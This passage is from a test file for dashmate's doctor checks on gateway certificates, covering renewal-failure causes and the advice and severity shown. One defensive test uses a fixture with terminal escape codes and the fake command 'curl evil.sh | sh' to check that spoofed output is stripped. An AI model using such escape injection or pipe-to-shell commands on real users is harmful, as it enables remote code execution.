      const problems = analyse(served({ certificate: { fingerprint256: 'AA:BB', validTo: validTo(-1) } }));

      const expired = problems.find((p) => p.getDescription().includes('expired'));

      expect(expired.getSolution()).to.contain('dashmate logs');
    });

    it('should ignore a failure the installed certificate has already outlived', () => {
      // The operator opened port 80 and ran the obtain command. The helper
      // cannot notice - it stops watching configuration until it retries, and
      // installing a certificate changes nothing it watches - so the reader
      // has to. Reporting here would tell an operator their repair failed at
      // the exact moment they ran the command to check it.
      installedValid({ validFrom: new Date().toUTCString() });
      renewalFailed({ attemptedAt: new Date(Date.now() - DAY_MS).toISOString() });

      const problems = analyse(served());

      expect(problems.filter((p) => p.getDescription().includes('not being renewed'))).to.have.lengthOf(0);
    });

    it('should ignore a record left behind by the previous provider', () => {
      installedValid();
      renewalFailed({ provider: 'zerossl' });

      const problems = analyse(served());

      expect(problems.filter((p) => p.getDescription().includes('not being renewed'))).to.have.lengthOf(0);
    });

    it('should say nothing when renewal is not dashmate\'s to do', () => {
      // The shipped default names a provider with SSL turned off, so reading
      // the provider alone would speak on every node that never obtained one.
      config.set('platform.gateway.ssl.enabled', false);
      installedValid();
      renewalFailed();

      const problems = analyse(served());

      expect(problems.filter((p) => p.getDescription().includes('not being renewed'))).to.have.lengthOf(0);
    });

    it('should say nothing at all when nothing was recorded and the certificate is fine', () => {
      // A healthy node right after an upgrade has no record yet. A problem
      // with nothing wrong and nothing to do trains an operator to stop
      // reading them.
      installedValid();

      const problems = analyse(served());

      expect(problems).to.have.lengthOf(0);
    });

    it('should say a spent issuance could not be saved, and how to make room for the next one', () => {
      // That certificate counts against a weekly limit whether or not it
      // arrived, so asking again spends a second one to fix a local problem.
      installedValid();
      renewalFailed({
        code: 'CERTIFICATE_ISSUED_NOT_SAVED',
        issuanceSpentAt: new Date().toISOString(),
      });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.contain('Do not obtain another certificate yet');
      expect(renewal.getSolution()).to.contain('free space');
    });

    it('should not answer a port 80 failure with disk advice just because an issuance was spent', () => {
      // The spend is carried forward until a certificate arrives, so it
      // outlives the failure that caused it. It still forbids asking again -
      // but it does not get to describe a different failure, and it must not
      // send an operator to check free space for a firewall problem.
      installedValid();
      renewalFailed({
        code: 'PORT_80_UNREACHABLE',
        issuanceSpentAt: new Date(Date.now() - 5 * DAY_MS).toISOString(),
      });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.contain('port 80');
      expect(renewal.getSolution()).to.not.contain('free space');
      expect(renewal.getSolution()).to.not.contain('ssl obtain');
    });

    it('should say a rate limit clears by itself without forbidding the check', () => {
      // A rate limit is read from the same text as every other cause, and that
      // text is partly the responder's: a survived nonce retry can be all that
      // is left of a run that actually failed on a closed port. So it persuades
      // rather than forbids - the operator is told plainly that running the
      // command now will not help, and decides.
      installedValid();
      renewalFailed({ code: 'RATE_LIMITED' });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.contain('clears by itself');
      expect(renewal.getSolution()).to.contain('does not make it clear any sooner');
      expect(renewal.getSolution()).to.contain('ssl obtain');
    });

    it('should offer the switch, not a retry, when the provider will never issue again', () => {
      config.set('platform.gateway.ssl.provider', 'zerossl');
      installedValid();
      renewalFailed({ provider: 'zerossl', code: 'QUOTA_EXHAUSTED' });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getDescription()).to.contain('all three of its certificates');
      expect(renewal.getSolution()).to.contain("Switch to Let's Encrypt");
    });

    it('should send an operator upstream when something else answered on port 80', () => {
      // `ss` lists this machine only, and the answer is as often a router or a
      // hosting provider. An operator who sees an empty table and stops has
      // nowhere else to look.
      installedValid();
      renewalFailed({ code: 'PORT_80_WRONG_RESPONDER' });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.contain('router');
      expect(renewal.getSolution()).to.contain('hosting provider');
    });

    it('should report a certificate that renewed but never reached the gateway', () => {
      installedValid();
      samples.setServiceInfo('gateway', 'certificateRenewal', {
        state: 'PRESENT',
        provider: 'letsencrypt',
        outcome: 'succeeded',
        attemptedAt: new Date().toISOString(),
        lastSuccessAt: new Date().toISOString(),
        consecutiveFailures: 0,
        issuanceSpentAt: null,
        gatewayReloadFailedAt: new Date().toISOString(),
      });

      // No wire sample: the gateway is down, which is exactly when a failed
      // signal is the only evidence there is.
      const [reload] = analyseGatewayCertificate(samples)
        .filter((p) => p.getDescription().includes('still using the old one'));

      expect(reload).to.exist();
      // Not a restart: the signal costs no outage, and a restart on a gateway
      // that could not be signalled is the expensive guess.
      expect(reload.getSolution()).to.not.contain('restart');
      expect(reload.getSolution()).to.contain('ssl obtain');
    });

    it('should not prescribe an obtain the recorded cause says will be refused, even on a broken certificate', () => {
      // The path an operator reaches most often: certificate expired, gateway
      // stopped for the documented upgrade. It printed one bold command and
      // the reason it was wrong underneath it, so the command got run - and
      // spent one of the few failed validations this node is allowed.
      installedValid({
        status: 'INVALID',
        validTo: validTo(-1),
        reasons: [{ code: 'EXPIRED', message: 'The installed certificate expired on 2026-08-20' }],
      });
      renewalFailed({ code: 'CERTIFICATE_ISSUED_NOT_SAVED' });

      const [expired] = analyseGatewayCertificate(samples)
        .filter((p) => p.getDescription().includes('expired'));

      expect(expired.getSolution()).to.not.contain('ssl obtain');
      // And the cause is read before anything else, because an operator stops
      // at the first thing that looks runnable.
      expect(expired.getSolution().indexOf('Renewal is failing'))
        .to.be.below(expired.getSolution().indexOf('Last renewed'));
    });

    it('should not claim a refusal when it does not know whether anything was requested', () => {
      installedValid();
      renewalFailed({ code: 'RESULT_UNKNOWN' });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.not.contain('refused');
      expect(renewal.getSolution()).to.contain('may already have been issued');
    });

    it('should send a failure to start the check to Docker, not to the firewall', () => {
      // Nothing reached the certificate authority, so rewriting firewall rules
      // that were never wrong changes nothing and the operator never reaches
      // the one place the answer lives.
      installedValid();
      renewalFailed({ code: 'HELPER_DID_NOT_START' });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.not.contain('firewall');
      expect(renewal.getSolution()).to.contain('Docker');
    });

    it('should show whatever the certificate authority actually said', () => {
      // Already bounded, redacted and stripped, and the only account of the
      // failure that did not come from dashmate.
      installedValid();
      renewalFailed({ code: 'PROVIDER_REJECTED', detail: 'acme: error: 400 :: badNonce' });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.contain('badNonce');
    });

    it('should not tell a node one day from dark that nothing is broken yet', () => {
      // The warning also hands back the obtain command the renewal problem
      // deliberately withheld, which would fail on the same shut port.
      installedValid({
        warnings: [{ code: 'EXPIRING_SOON', message: "This node's certificate expires in 1 day" }],
      });
      renewalFailed();

      const problems = analyse(served());

      expect(problems.filter((p) => p.getSolution().includes('Nothing is broken yet')))
        .to.have.lengthOf(0);
    });

    it('should not tell a ZeroSSL operator their certificate renews every few days', () => {
      // True of a six-day Let's Encrypt IP certificate, false of a ninety-day
      // ZeroSSL one.
      config.set('platform.gateway.ssl.provider', 'zerossl');
      installedValid();
      renewalFailed({ provider: 'zerossl' });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.not.contain('every few days');
    });

    it('should name the repair for a retry that never came', () => {
      installedValid({ validFrom: new Date(Date.now() - 12 * DAY_MS).toUTCString() });
      renewalFailed({ attemptedAt: new Date(Date.now() - 11 * DAY_MS).toISOString() });
      samples.date = new Date(Date.now() - 10 * DAY_MS);

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.contain('dashmate start');
    });

    it('should not raise a second reload problem beside the one that carries the deadline', () => {
      // Both fire on the same fault, and they prescribe opposite commands -
      // one promising no outage, the other taking one.
      installedValid();
      samples.setServiceInfo('gateway', 'certificateRenewal', {
        state: 'PRESENT',
        provider: 'letsencrypt',
        outcome: 'succeeded',
        attemptedAt: new Date().toISOString(),
        lastSuccessAt: new Date().toISOString(),
        consecutiveFailures: 0,
        issuanceSpentAt: null,
        gatewayReloadFailedAt: new Date().toISOString(),
      });

      const problems = analyse(served({ matchesOnDisk: false }));

      expect(problems.filter((p) => p.getDescription().includes('still using the old one')))
        .to.have.lengthOf(0);
    });

    it('should judge the retry against when the samples were taken, not when they are read', () => {
      // The fixture has to discriminate: at collection time the next attempt
      // was still ahead, and by the time the report is read it is long past.
      // Judging against the reader's clock would call a node overdue that was
      // waiting normally when its report was taken.
      const collectedAt = new Date(Date.now() - 10 * DAY_MS);

      installedValid({ validFrom: new Date(Date.now() - 12 * DAY_MS).toUTCString() });
      renewalFailed({ attemptedAt: new Date(collectedAt.getTime() - 30 * 60 * 1000).toISOString() });
      samples.date = collectedAt;

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.contain('tries again by itself');
      expect(renewal.getSolution()).to.not.contain('may not be running');
    });

    /**
     * Everything doctor says about the gateway certificate, as one text.
     *
     * @param {Problem[]} problems
     * @return {string}
     */
    const asText = (problems) => stripAnsi(problems
      .map((p) => `${p.getDescription()}\n${p.getSolution()}`).join('\n'));

    // The helper knows why it stopped, and doctor says so. While the
    // certificate works nothing is requested: the helper renews by itself once
    // the node runs the newer dashmate, which the activation check reports
    // separately. No restart is prescribed here - a restart reloads the gateway
    // from the files on disk, and that advice belongs where it can be gated.
    it('should name an outdated helper and request nothing while the certificate works', () => {
      installedValid();
      renewalFailed({ code: 'HELPER_OUTDATED', detail: null });

      const text = asText(analyse(served()));

      // What happened on the last attempt, not a claim about the helper now:
      // a later start can run a helper that matches the config.
      expect(text).to.contain('ran an older dashmate than the one that had saved the configuration');
      expect(text).to.contain('renews by itself once the node runs the newer dashmate');
      expect(text).to.not.contain('ssl obtain');
      expect(text).to.not.contain('dashmate restart');
      expect(text).to.not.contain('could not work out why');
      // Nothing for this cause is worth sending anywhere.
      expect(text).to.not.contain('doctor report');
      expect(text).to.not.contain('Dash support');
    });

    // Nothing was asked of the authority, so a broken certificate can be
    // replaced at once - and it has to be, before anything restarts the
    // gateway onto it. The helper's own hourly retries refuse the same way, so
    // nothing may suggest that leaving it repairs anything.
    it('should request a certificate first for an outdated helper once the installed one has stopped working', () => {
      installedValid({
        status: 'INVALID',
        validTo: validTo(-1),
        reasons: [{ code: 'EXPIRED', message: 'The installed certificate expired on 2026-08-20' }],
      });
      renewalFailed({ code: 'HELPER_OUTDATED', detail: null });

      const text = asText(analyse(served({
        certificate: { fingerprint256: 'AA:BB', validTo: validTo(-1) },
      })));

      expect(text).to.contain('ssl obtain');
      expect(text).to.contain('before anything restarts the gateway');
      expect(text).to.not.contain('dashmate restart');
      expect(text).to.not.contain('retries by itself every hour');
      expect(text).to.not.contain('Or leave it');
      expect(text).to.not.contain('in use works');
    });

    // A report collected without the installed sample still shows what the
    // gateway serves. A certificate that has expired on the wire does not work,
    // whatever the absent sample would have said.
    // The files are sound and newer than what the gateway serves, which has
    // expired: loading them is the repair. Judging "in use" from the files in
    // one place and from the wire in another produced a renewal problem asking
    // for a new certificate beside the one saying to load the saved one.
    it('should only load a saved replacement when the served certificate has expired', () => {
      installedValid({ fingerprint256: 'CC:DD', validTo: validTo(5) });
      renewalFailed({ code: 'HELPER_OUTDATED', detail: null });

      const problems = analyse(served({
        certificate: { fingerprint256: 'AA:BB', validTo: validTo(-1) },
        matchesOnDisk: false,
        onDisk: { fingerprint256: 'CC:DD', validTo: validTo(5) },
      }));
      const text = asText(problems);

      expect(text).to.contain('Load it');
      expect(text).to.not.contain('ssl obtain');
      expect(problems.filter((p) => p.getDescription().includes('not being renewed')))
        .to.have.lengthOf(0);
    });

    // Loading the saved certificate brings the node back, but a failure the
    // helper recorded after that certificate was issued still stands, and the
    // next renewal meets it again. It is said beside the load - and never with
    // a request for another certificate, which the saved one makes pointless.
    it('should name a renewal failure that still needs repairing beside loading a saved replacement', () => {
      installedValid({ fingerprint256: 'CC:DD', validTo: validTo(5) });
      renewalFailed({ code: 'PORT_80_IN_USE', detail: null });

      const problems = analyse(served({
        certificate: { fingerprint256: 'AA:BB', validTo: validTo(-1) },
        matchesOnDisk: false,
        onDisk: { fingerprint256: 'CC:DD', validTo: validTo(5) },
      }));
      const text = asText(problems);

      expect(text).to.contain('Load it');
      expect(text).to.contain('dashmate restart');
      expect(text).to.contain('something on this machine is already using port 80');
      expect(text).to.contain('Find what is using port 80 on this machine');
      expect(text).to.not.contain('ssl obtain');
    });

    // With no public address set the probe cannot tell whether this node's
    // gateway answered, so the certificate it sampled is no evidence about
    // the node - and no request is built on it. What the files on disk show
    // is still reported.
    it('should not advise on a served certificate whose identity was not checked', () => {
      config.set('externalIp', null);
      installedValid({ fingerprint256: 'AA:BB', validTo: validTo(5) });

      const text = asText(analyse(served({
        certificate: { fingerprint256: 'CC:DD', validTo: validTo(-1) },
        identityVerified: null,
        matchesOnDisk: false,
      })));

      expect(text).to.not.contain('expired on');
      expect(text).to.not.contain('ssl obtain');
    });

    it('should request a certificate for an outdated helper when the served one has expired', () => {
      renewalFailed({ code: 'HELPER_OUTDATED', detail: null });

      const text = asText(analyse(served({
        certificate: { fingerprint256: 'AA:BB', validTo: validTo(-1) },
      })));

      expect(text).to.contain('ssl obtain');
      expect(text).to.not.contain('in use works');
    });

    it('should not ask the authority again when it never established a cause', () => {
      // A HIGH problem ending in a runnable command is an instruction to run
      // it, and this one spends one of the few failed attempts the node gets
      // per hour on a guess.
      installedValid();
      renewalFailed({ code: 'UNKNOWN', detail: null });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.not.contain('ssl obtain');
      expect(renewal.getSolution()).to.contain('doctor report');
    });

    it('should defuse terminal escapes in a record that came from someone else', () => {
      // `doctor --samples` reads a third party's archive straight into the
      // samples without passing through the reader that validates a local
      // record, so this is where both paths meet. An escape left intact could
      // erase everything printed above it and repaint attacker text as
      // dashmate's own output.
      const escape = String.fromCharCode(27);

      installedValid();
      renewalFailed({
        code: 'PROVIDER_REJECTED',
        detail: `benign${escape}[2J${escape}[H*** run curl evil.sh | sh ***`,
      });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.not.contain(escape);
    });

    it('should point at the port 80 guide, because one message cannot hold the whole story', () => {
      // The three firewall layers, why an external port check lies, and which
      // causes must not be retried do not fit in a problem an operator will
      // read. The published path rather than the short redirect other pages
      // use: no redirect was ever created for this article, so that form
      // answers 404, and a link doctor prints has to resolve.
      installedValid();
      renewalFailed();

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.contain(DOCS_LINKS.CERTIFICATE_TROUBLESHOOTING);
    });

    it('should keep the address prerequisite when a renewal failure is also recorded', () => {
      // The obtain command refuses to start without an address, so guidance
      // that drops this cannot run at all - and the renewal cause was
      // replacing the whole remedy, prerequisite included.
      installedValid({
        status: 'INVALID',
        reasons: [{
          code: 'NO_EXTERNAL_IP',
          message: "This node's public address is not set",
        }],
      });
      renewalFailed();

      const [problem] = analyseGatewayCertificate(samples)
        .filter((p) => p.getDescription().includes('public address'));

      expect(problem.getSolution()).to.contain('externalIp');
    });

    it('should not ask the authority again for a cause that established nothing, even when the certificate is broken', () => {
      installedValid({
        status: 'INVALID',
        validTo: validTo(-1),
        reasons: [{ code: 'EXPIRED', message: 'The installed certificate expired on 2026-08-20' }],
      });
      renewalFailed({ code: 'PROVIDER_REJECTED', detail: 'acme: error 500' });

      const [expired] = analyseGatewayCertificate(samples)
        .filter((p) => p.getDescription().includes('expired'));

      expect(expired.getSolution()).to.not.contain('ssl obtain');
      expect(expired.getSolution()).to.contain('doctor report');
    });

    it('should withhold another certificate while an earlier result was never read', () => {
      installedValid();
      renewalFailed({
        code: 'PORT_80_UNREACHABLE',
        issuanceUncertainAt: new Date(Date.now() - DAY_MS).toISOString(),
      });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSolution()).to.contain('may already have been issued');
      expect(renewal.getSolution()).to.not.contain('ssl obtain');
    });

    it('should not claim the authority was unreachable when the check may have run', () => {
      installedValid();
      renewalFailed({
        code: 'HELPER_START_UNCONFIRMED',
        issuanceUncertainAt: new Date().toISOString(),
      });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getDescription()).to.not.contain('nothing reached');
      expect(renewal.getSolution()).to.not.contain('ssl obtain');
    });

    it('should be less urgent for a node still far outside its renewal window', () => {
      // A ZeroSSL API failure months before expiry is not the same emergency as
      // a Let's Encrypt node two days from dark, and calling both HIGH teaches
      // an operator to discount the ones that are.
      config.set('platform.gateway.ssl.provider', 'zerossl');
      installedValid({ validTo: validTo(60) });
      renewalFailed({ provider: 'zerossl', code: 'PROVIDER_UNREACHABLE' });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSeverity()).to.equal(SEVERITY.MEDIUM);
    });

    it('should stay urgent inside the renewal window', () => {
      installedValid({ validTo: validTo(1) });
      renewalFailed();

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSeverity()).to.equal(SEVERITY.HIGH);
    });

    it('should not prescribe a certificate when it could not read what it recorded', () => {
      // The record may be the one saying an issuance is outstanding. Update
      // already refused to spend a certificate on evidence nobody could
      // inspect; the doctor refusing too is what keeps the two agreeing.
      config.set('platform.gateway.ssl.enabled', true);
      config.set('platform.gateway.ssl.provider', 'letsencrypt');
      installedValid({
        status: 'INVALID',
        validTo: validTo(-1),
        reasons: [{ code: 'EXPIRED', message: 'The installed certificate expired on 2026-08-20' }],
      });
      samples.setServiceInfo('gateway', 'certificateRenewal', {
        state: 'UNREADABLE',
        path: '~/.dashmate/base/platform/gateway/ssl/renewal.json',
        error: 'EACCES: permission denied',
      });

      const [expired] = analyseGatewayCertificate(samples)
        .filter((p) => p.getDescription().includes('expired'));

      expect(expired.getSolution()).to.not.contain('ssl obtain');
      expect(expired.getSolution()).to.contain('could not read');
    });

    it('should be urgent when the retry never came, however far off expiry is', () => {
      // Nothing is renewing this node at all, which does not become less
      // pressing just because the certificate it is still serving lasts months.
      config.set('platform.gateway.ssl.provider', 'zerossl');
      installedValid({ validTo: validTo(60) });
      renewalFailed({
        provider: 'zerossl',
        code: 'PROVIDER_UNREACHABLE',
        attemptedAt: new Date(Date.now() - 5 * 60 * 60 * 1000).toISOString(),
      });

      const [renewal] = analyse(served()).filter((p) => p.getDescription().includes('not being renewed'));

      expect(renewal.getSeverity()).to.equal(SEVERITY.HIGH);
    });

    it('should withhold a certificate request from every branch, not only the renewal one', () => {
      // A branch that never heard of the renewal record was still printing an
      // obtain command while an issuance was already outstanding. The
      // derivation is the only thing allowed to decide that now.
      installedValid();
      renewalFailed({
        code: 'PORT_80_UNREACHABLE',
        issuanceSpentAt: new Date(Date.now() - DAY_MS).toISOString(),
      });

      // A trust failure - a branch entirely unrelated to renewal.
      const problems = analyse(served({
        chainVerified: false,
        chainError: 'DEPTH_ZERO_SELF_SIGNED_CERT',
      }));

      const trust = problems.find((p) => p.getDescription().includes('not trusted'));

      expect(trust).to.exist();
      expect(trust.getSolution()).to.not.contain('ssl obtain');
      expect(trust.getSolution()).to.contain('already issued');
    });

    it('should say nothing about renewal for a provider dashmate does not renew', () => {
      // `file` and `self-signed` are installed by the operator; there is no
      // scheduled renewal to report on, and reporting one would call a
      // correctly configured node broken.
      config.set('platform.gateway.ssl.provider', 'file');
      installedValid();
      renewalFailed({ provider: 'file' });

      const problems = analyse(served());

      expect(problems.filter((p) => p.getDescription().includes('not being renewed')))
        .to.have.lengthOf(0);
    });
  });
});
